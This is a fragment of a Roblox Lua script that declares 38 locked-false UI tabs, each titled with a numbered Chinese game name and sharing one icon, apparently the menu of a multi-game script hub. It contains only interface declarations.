    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_1 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "90生存僵尸竞技场",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_2 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "91烤或死",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_3 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "92河北唐县",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_4 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "93穷小子打工日记",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_5 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "94定时炸弹",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_6 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "95建造一辆车",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_7 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "96将奇怪的事情发生",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_8 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "97疯狂电梯",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_9 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "98有趣电梯",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_10 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "99后悔电梯",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_11 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "100nico的下一个机器人",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_12 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "101摆摊世界",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_13 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "102警笛头",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_14 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "103彩虹朋友",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_15 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "104凌晨三点后",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_16 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "105逃离岩浆",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_17 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "106闪光",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_18 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "107毛皮感染爆发",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_19 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "108木符99天",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_20 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "109MEG无尽现实",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_21 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "110死亡避难所",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_22 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "111掉头逃跑",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_23 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "112勾中啦",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_24 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "113刀战紧急吃",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_25 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "114青鬼故事",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_26 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "115杰克",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_27 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "116奇怪严格的父亲",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_28 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "117奇怪严格的老师",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_29 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "118寻宝模拟器",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_30 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "119死亡球",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_31 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "120第8号出口",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_32 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "121球拍对手",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_33 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "122方块故事",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_34 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "123杀手vs警长",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_35 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "124排球传奇",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_36 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "125起床战争",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_37 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "126半夜卖玉米卷",
    ["Icon"] = "rbxassetid://87107069659024",
})

local Tab_38 = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "127地下城任务",
    ["Icon"] = "rbxassetid://87107069659024",
})
